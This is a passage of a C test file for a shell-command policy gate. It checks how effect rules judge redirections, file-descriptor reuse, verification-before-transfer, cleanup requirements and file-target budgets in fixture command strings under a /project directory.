  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("transform_fixture");
  add_command_pattern(commands, "exec");
  st_policy_t *owner = command_policy("transform_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60124,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_OWNER | SG_EFFECT_JOIN_FILE,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN_TRUNCATE},
      .second = {.kind = SG_EFFECT_COMMAND_STDIN_FILE_IN_TREE,
                 .owner_policy = owner,
                 .path = "/project",
                 .path_length = sizeof("/project") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  limits.capture_output_opens = true;
  sg_effect_result_t hit =
      check_with_limits(gate, "transform_fixture <./input >input >output",
                        &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60124);
  CHECK(hit.first_owner == hit.second_owner);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  check_with_limits(gate, "transform_fixture 3<input <&3 >input", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60124);
  check_with_limits(gate, "transform_fixture <input <other >input", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "transform_fixture <input >>input", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "transform_fixture <input; transform_fixture >input",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  rule.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "transform_fixture </dev/stdin >input", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 60124);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_stdin_file_matches_declared_operand(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture *");
  add_command_pattern(commands, "exec");
  add_command_pattern(commands, "cd *");
  st_policy_t *owner = command_policy("inspect_fixture *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {
      .shape_policy = owner,
      .command = OPERAND_TEXT("inspect_fixture"),
      .argument = 1,
      .file_prefix = OPERAND_TEXT("--input=")};
  const sg_effect_rule_t rule = {
      .id = 60123,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_FILE_IS_OPERAND,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  check_with_limits(gate, "inspect_fixture --input=incoming/a <./incoming/a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "inspect_fixture --input=incoming/a <incoming/a <other",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60123);
  check_with_limits(
      gate,
      "exec 3<incoming/a && cd ./incoming && inspect_fixture --input=a <&3",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
      "exec 3<incoming/a && cd ./elsewhere && inspect_fixture --input=a <&3",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60123);
  check_with_limits(gate, "inspect_fixture --input=incoming/a </dev/stdin",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60123);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_workspace_input_across_alternative_opens(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "exec");
  add_command_pattern(commands, "exit 1");
  add_command_pattern(commands, "probe");
  st_policy_t *owner = command_policy("inspect_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_rule_t rule = {
      .id = 60143,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_FILE_IN_ENV_TREE,
                .environment_name = "JOB_ROOT",
                .environment_name_length = sizeof("JOB_ROOT") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  limits.capture_launch_stdin = true;
  check_with_limits(gate,
                    "if probe; then exec <in/data || exit 1; "
                    "else exec <./in/data || exit 1; fi; JOB_ROOT=/project/in "
                    "inspect_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check_with_limits(gate,
                    "if probe; then exec <in/data || exit 1; "
                    "else exec <./in/data || exit 1; fi; "
                    "JOB_ROOT=/project/other inspect_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60143);
  check_with_limits(gate,
                    "if probe; then exec <in/data || exit 1; "
                    "else exec <./outside || exit 1; fi; JOB_ROOT=/project/in "
                    "inspect_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60143);
  check_with_limits(gate, "JOB_ROOT=/project/in inspect_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60143);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(owner);
}

static void test_stdin_launch_file_in_tree(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_HERESTRING) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "exec");
  st_policy_t *owner = command_policy("inspect_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_rule_t rule = {
      .id = 60122,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_FILE_IN_TREE,
                .owner_policy = owner,
                .path = "/project/incoming",
                .path_length = sizeof("/project/incoming") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  check_with_limits(gate, "inspect_fixture <incoming/data", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 3<incoming/data && inspect_fixture <&3",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, "inspect_fixture <incoming/data <public", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 60122);
  CHECK(graph.nodes[hit.first_owner].cmd.launch_stdin_file != 0);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check_with_limits(gate, "inspect_fixture </dev/stdin", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60122);
  check_with_limits(gate, "inspect_fixture <incoming/../public", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60122);
  check_with_limits(gate, "inspect_fixture <<<document", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60122);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_interleaved_open_directions(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "emit_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *emit = command_policy("emit_fixture");
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  limits.capture_output_opens = true;
  enum { RULES = 2048 };
  sg_effect_rule_t *rules = calloc(RULES, sizeof(*rules));
  CHECK(rules);
  for (unsigned j = 0; j < RULES; ++j) {
    bool output = j % 2u == 0;
    rules[j] = (sg_effect_rule_t){
        .id = j + 1u,
        .action = SG_EFFECT_DENY_IF,
        .outcome = SG_VERDICT_DENY,
        .first = {.kind = output ? SG_EFFECT_OUTPUT_OPEN : SG_EFFECT_INPUT_OPEN,
                  .owner_policy = emit,
                  .path = j % 4u < 2u ? "/project" : "/project/private",
                  .path_length = j % 4u < 2u ? sizeof("/project") - 1u
                                             : sizeof("/project/private") - 1u,
                  .file_path_match = SG_EFFECT_PATH_IN_TREE},
    };
  }
  /* Use changing lexical scopes without rescanning the underlying paths.
   * The last selector is the only one admitting the actual input owner. */
  rules[RULES - 1u].first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, rules, RULES) == SG_OK);
  sg_effect_result_t hit = check_with_limits(
      gate, "inspect_fixture <>private/item <public >public-output", &limits,
      SG_EFFECT_MATCH, SG_VERDICT_DENY, RULES);
  /* Borrow the already built graph. The 2,048 rules switch scopes, but
   * only the retained documents are normalized. Allow both scopes to run
   * their phase tests, not one normalization per policy. */
  size_t before =
      shellsplit_test_metadata_work(SHELLSPLIT_TEST_WORK_PATH_NORMALIZATION);
  sg_effect_result_t repeated;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &repeated) ==
        SG_OK);
  CHECK(repeated.status == SG_EFFECT_MATCH && repeated.rule_id == RULES);
  CHECK(shellsplit_test_metadata_work(SHELLSPLIT_TEST_WORK_PATH_NORMALIZATION) -
            before <
        256u);
  CHECK(graph.edges[hit.first_edge].to == hit.first_owner);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  check_with_limits(gate, "inspect_fixture <public >private/item", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  free(rules);
  sg_gate_free(gate);
  st_policy_free(emit);
  st_policy_free(commands);
}

static void test_final_file_binding_requires_prior_verification(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("verify_path *");
  add_command_pattern(commands, "transfer_fixture");
  add_command_pattern(commands, "invalidate_path *");
  add_command_pattern(commands, "exec");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *transfer = command_policy("transfer_fixture");
  st_policy_t *verify = command_policy("verify_path *");
  st_policy_t *invalidate = command_policy("invalidate_path *");
  const sg_effect_operand_model_t key = {.shape_policy = verify,
                                         .command = OPERAND_TEXT("verify_path"),
                                         .argument = 1};
  const sg_effect_operand_model_t reset = {.shape_policy = invalidate,
                                           .command =
                                               OPERAND_TEXT("invalidate_path"),
                                           .argument = 1};
  const sg_effect_clause_t invalidator = {.kind =
                                              SG_EFFECT_COMMAND_FILE_OPERAND,
                                          .owner_policy = invalidate,
                                          .operand_model = &reset};
  sg_effect_rule_t rule = {
      .id = 60147,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_FILE,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_FILE_IN_TREE,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u,
                .owner_policy = transfer},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = verify,
                 .operand_model = &key},
      .invalidator = &invalidator,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  limits.capture_launch_output_files = true;
  check_with_limits(gate,
                    "verify_path private/a && transfer_fixture <private/./a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "exec 3<private/a && verify_path private/a && transfer_fixture <&3",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60147);
  shell_flow_graph_t unsupported;
  CHECK(!shell_flow_graph_build(&graph, &unsupported));
  check_with_limits(gate, "verify_path private/a; transfer_fixture <private/a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60147);
  check_with_limits(gate,
                    "verify_path private/b && transfer_fixture <private/a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60147);
  check_with_limits(gate,
                    "verify_path private/a && invalidate_path private/a && "
                    "transfer_fixture <private/a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60147);
  check_with_limits(gate, "transfer_fixture <public", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.kind = SG_EFFECT_COMMAND_OUTPUT_FILE_IN_TREE;
  rule.first.output_descriptor = 1;
  sg_effect_rule_t paired[] = {rule, rule};
  paired[1].first.output_descriptor = 2;
  paired[1].id = 60148;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check_with_limits(
      gate, "verify_path private/a && transfer_fixture >private/a 2>private/b",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60148);
  sg_gate_free(gate);
  st_policy_free(transfer);
  st_policy_free(verify);
  st_policy_free(invalidate);
  st_policy_free(commands);
}

static void test_cleanup_of_selected_launch_binding(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit_fixture");
  add_command_pattern(commands, "cleanup_path *");
  st_policy_t *emit = command_policy("emit_fixture");
  st_policy_t *clean = command_policy("cleanup_path *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {.shape_policy = clean,
                                           .command =
                                               OPERAND_TEXT("cleanup_path"),
                                           .argument = 1};
  sg_effect_rule_t rule = {
      .id = 60149,
      .action = SG_EFFECT_REQUIRE_CLEANUP_AFTER_CREATOR_RETURN,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_FILE,
      .first = {.kind = SG_EFFECT_COMMAND_OUTPUT_FILE_IN_TREE,
                .output_descriptor = 2,
                .path = "/project/session",
                .path_length = sizeof("/project/session") - 1u,
                .owner_policy = emit},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = clean,
                 .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_output_files = true;
  check_with_limits(gate, "emit_fixture 2>session/a; cleanup_path session/./a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit_fixture 2>session/a && cleanup_path session/a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60149);
  check_with_limits(gate, "emit_fixture 2>session/a; cleanup_path session/b",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60149);
  check_with_limits(gate, "emit_fixture 2>session/a 2>outside", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.cleanup_requires_success = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "emit_fixture 2>session/a; cleanup_path session/a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60149);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(emit);
  st_policy_free(clean);
}

static void test_input_open_cleanup(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "cleanup_path *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *cleanup = command_policy("cleanup_path *");
  const sg_effect_operand_model_t cleanup_model = {
      .shape_policy = cleanup,
      .command = OPERAND_TEXT("cleanup_path"),
      .argument = 1};
  sg_effect_rule_t rule = {
      .id = 60121,
      .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_FILE,
      .first = {.kind = SG_EFFECT_INPUT_OPEN,
                .path = "/project/session",
                .path_length = sizeof("/project/session") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = cleanup,
                 .operand_model = &cleanup_model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  check_with_limits(
      gate,
      "inspect_fixture <session/input <public; cleanup_path session/input",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit = check_with_limits(
      gate, "inspect_fixture <session/input && cleanup_path session/input",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60121);
  CHECK(graph.edges[hit.first_edge].to == hit.first_owner);
  check_with_limits(
      gate, "inspect_fixture <session/input; cleanup_path session/other",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60121);
  rule.cleanup_exits = SG_EFFECT_CLEANUP_EXIT_SUCCESS;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(
      gate, "inspect_fixture <session/input && cleanup_path session/input",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.path = "/project/session/input";
  rule.first.path_length = sizeof("/project/session/input") - 1u;
  rule.first.file_path_match = SG_EFFECT_PATH_EXACT;
  rule.cleanup_exits = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(
      gate, "inspect_fixture <session/input; cleanup_path ./session/input",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(cleanup);
  st_policy_free(commands);
}

static void test_fresh_input_open(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("inspect_fixture");
  add_command_pattern(commands, "produce_path *");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *produce = command_policy("produce_path *");
  const sg_effect_operand_model_t producer = {.shape_policy = produce,
                                              .command =
                                                  OPERAND_TEXT("produce_path"),
                                              .argument = 1};
  sg_effect_rule_t rule = {
      .id = 60119,
      .action = SG_EFFECT_REQUIRE_FRESH_FILE_CAPTURED,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_FILE,
      .first = {.kind = SG_EFFECT_INPUT_OPEN,
                .path = "/project/artifacts",
                .path_length = sizeof("/project/artifacts") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = produce,
                 .operand_model = &producer},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  limits.capture_output_opens = true;
  check_with_limits(gate,
                    "produce_path artifacts/a && inspect_fixture <artifacts/a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "produce_path artifacts/a && : >artifacts/b >public; "
                    "inspect_fixture <artifacts/a",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60119);
  check_with_limits(gate,
                    "produce_path artifacts/a && { : >artifacts/b >public; "
                    "inspect_fixture <artifacts/a; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "produce_path artifacts/a && { : >artifacts/a >public; "
                    "inspect_fixture <artifacts/a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60119);
  check_with_limits(gate,
                    "produce_path artifacts/a && { produce_path artifacts/a; "
                    "inspect_fixture <artifacts/a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60119);
  sg_effect_rule_t both[] = {rule, rule};
  both[0].action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS;
  both[0].id = 60120;
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  check_with_limits(gate,
                    "produce_path artifacts/a && { : >artifacts/a >public; "
                    "inspect_fixture <artifacts/a; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60119);
  sg_gate_free(gate);
  st_policy_free(produce);
  st_policy_free(commands);
}

static void test_declared_path_tail_route_budgets(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("discard_many -- *");
  add_command_pattern(owner, "discard_many -- * *");
  add_command_pattern(owner, "discard_many -- * * *");
  add_command_pattern(owner, "discard_many -- * * * *");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {.shape_policy = owner,
                                           .command =
                                               OPERAND_TEXT("discard_many"),
                                           .argument = 2};
  sg_effect_clause_t tail = {.kind = SG_EFFECT_COMMAND_FILE_TAIL,
                             .owner_policy = owner,
                             .operand_model = &model};
  sg_effect_rule_t rule = {
      .id = 60136,
      .action = SG_EFFECT_REQUIRE_AT_MOST_THREE_FILE_TARGETS,
      .outcome = SG_VERDICT_DENY,
      .first = tail,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "discard_many -- a b c ./c", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "discard_many -- a b; discard_many -- c d", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60136);
  check(gate, "discard_many -- a b c d", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        60136);
  check(gate, "discard_many -- a \"$file\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        60136);
  rule.action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  rule.max_attempts = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "discard_many -- a ./a b", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "discard_many -- a ./a /project/a", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60136);

  rule.first =
      (sg_effect_clause_t){.kind = SG_EFFECT_PATHNAME_OPEN_BUDGET,
                           .path = "/project/private",
                           .path_length = sizeof("/project/private") - 1u,
                           .file_path_match = SG_EFFECT_PATH_IN_TREE};
  rule.second = tail;
  rule.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  limits.capture_output_opens = true;
  check_with_limits(gate, "discard_many -- private/a public/a <private/a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit = check_with_limits(
      gate, "discard_many -- private/a private/./a public/a <private/a",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60136);
  CHECK(hit.first_edge == UINT32_MAX);
  sg_gate_free(gate);
  st_policy_free(owner);
}

static void test_combined_pathname_open_budget(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *commands = command_policy("worker_fixture");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60129,
      .action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_PATHNAME_OPEN_BUDGET,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_input_opens = true;
  limits.capture_output_opens = true;
  check_with_limits(gate, "worker_fixture <private/a >private/./a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, "worker_fixture <private/a >private/b", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60129);
  const shell_dep_edge_t *edge = &graph.edges[hit.first_edge];
  CHECK((edge->from == hit.first_owner) != (edge->to == hit.first_owner));
  check_with_limits(gate,
                    "if probe; then worker_fixture <private/a; else "
                    "worker_fixture >private/b; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  rule.action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  rule.max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "worker_fixture <>private/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker_fixture <private/a >private/./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60129);
  check_with_limits(gate, "worker_fixture <private/a >private/b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.action = SG_EFFECT_REQUIRE_AT_MOST_THREE_FILE_TARGETS;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(
      gate, "worker_fixture <private/a >private/b <>private/c >private/./c",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "worker_fixture <private/a >private/b <>private/c >private/d",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, rule.id);
  check_with_limits(
      gate,
      "if probe; then worker_fixture <private/a >private/b; else "
      "worker_fixture <private/c >private/d; fi; worker_fixture <>private/e",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_original_open_modes_select_route_budget(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("worker_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60145,
      .action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS,
      .max_attempts = 1,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_PATHNAME_OPEN_BUDGET,
                .path_open_modes = 1u << SHELL_DEP_PATH_OPEN_APPEND},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  check_with_limits(gate, "worker_fixture <a >a >>a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker_fixture >>a >>./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60145);
  rule.first.path_open_modes = 1u << SHELL_DEP_PATH_OPEN_READ;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  limits.capture_output_opens = false;
  limits.capture_input_opens = true;
  check_with_limits(gate, "worker_fixture <a >>a", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "worker_fixture <a <./a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 60145);

  sg_effect_rule_t both[] = {rule, rule};
  both[1].id = 60146;
  both[1].first.path_open_modes = 1u << SHELL_DEP_PATH_OPEN_READ_WRITE;
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  limits.capture_output_opens = true;
  check_with_limits(gate, "worker_fixture <>a", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "worker_fixture <>a <>./a", &limits,
